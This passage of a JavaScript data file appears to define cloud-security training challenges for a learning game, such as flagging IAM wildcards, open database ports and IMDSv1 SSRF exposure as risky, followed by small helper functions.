            wrongHint: 'Enable Server-Side Encryption at Rest for cloud storage!'
          },
          {
            id: 'c_star',
            title: 'IAM Policy Wildcard ("Action": "*", "Resource": "*")',
            desc: 'Gives a small report-reader bot full Admin power over the entire cloud!',
            startOn: true,
            targetOn: false,
            wrongHint: 'Turn OFF wildcard IAM "*" access to follow Least Privilege!'
          },
          {
            id: 'c_mfa',
            title: 'Bucket Versioning + MFA Delete Protection',
            desc: 'Stops ransomware or accidental clicks from wiping backups permanently.',
            startOn: false,
            targetOn: true,
            wrongHint: 'Enable Versioning + MFA Delete so cloud backups stay recoverable!'
          }
        ]
      },
      {
        id: 'gym_cloud_t3',
        tier: 3,
        title: 'Zero-Trust & Cloud Defense Sprint',
        subtitle: 'Timed Challenge | Best Time + Specialist Guide Card',
        prereqId: 'gym_cloud_t2',
        timed: true,
        mechanic: 'sorter',
        goal: 'Beat the clock! Judge 4 cloud & network security group configs as SECURE / ZERO-TRUST or EXPOSED / RISKY!',
        buckets: [
          { id: 'ok', label: 'SECURE / ZERO-TRUST' },
          { id: 'bad', label: 'EXPOSED / RISKY' }
        ],
        items: [
          {
            badge: 'SPRINT 1 / 4 // SECURITY GROUP',
            title: 'PostgreSQL Port 5432 open to 0.0.0.0/0 (Entire Internet)',
            detail: 'Allows automated scanners worldwide to hit the production database directly.',
            answer: 'bad',
            okMsg: 'Exposed! Restrict database ports strictly to the private app subnet.',
            wrongHint: '0.0.0.0/0 means the entire Internet! Opening a DB port to the world is EXPOSED / RISKY!'
          },
          {
            badge: 'SPRINT 2 / 4 // PRIVATE SUBNET',
            title: 'Internal API sits on 10.20.4.15 behind an HTTPS Load Balancer',
            detail: 'Uses private RFC1918 IP with zero direct public exposure.',
            answer: 'ok',
            okMsg: 'Secure! Private subnets + TLS load balancer protect internal APIs cleanly.',
            wrongHint: '10.x.x.x is a private subnet hidden behind an HTTPS load balancer: SECURE!'
          },
          {
            badge: 'SPRINT 3 / 4 // ZERO TRUST',
            title: 'Require MFA + scoped short-lived token even for requests on Campus Wi-Fi',
            detail: 'Never assumes "inside the building Wi-Fi = automatically trusted".',
            answer: 'ok',
            okMsg: 'Zero Trust! Verify explicitly on every request regardless of network location.',
            wrongHint: 'Always verifying identity even on internal Wi-Fi is the core of ZERO-TRUST!'
          },
          {
            badge: 'SPRINT 4 / 4 // CLOUD METADATA',
            title: 'Allow unauthenticated SSRF fetch to 169.254.169.254 (IMDSv1)',
            detail: 'Old IMDSv1 lets URL-fetcher bugs steal temporary cloud instance IAM credentials!',
            answer: 'bad',
            okMsg: 'Exposed! Always enforce IMDSv2 session tokens and block metadata SSRF.',
            wrongHint: 'IMDSv1 at 169.254.169.254 leaks cloud credentials via SSRF: EXPOSED / RISKY!'
          }
        ]
      }
    ]
  }
};

export const ALL_GYM_GUIDE_CARDS = GYM_TRACK_ORDER.map((id) => GYM_TRACKS[id].guideCard);

export function getGymTrackByMentor(mentorTarget) {
  return Object.values(GYM_TRACKS).find((t) => t.mentorTarget === mentorTarget) || null;
}
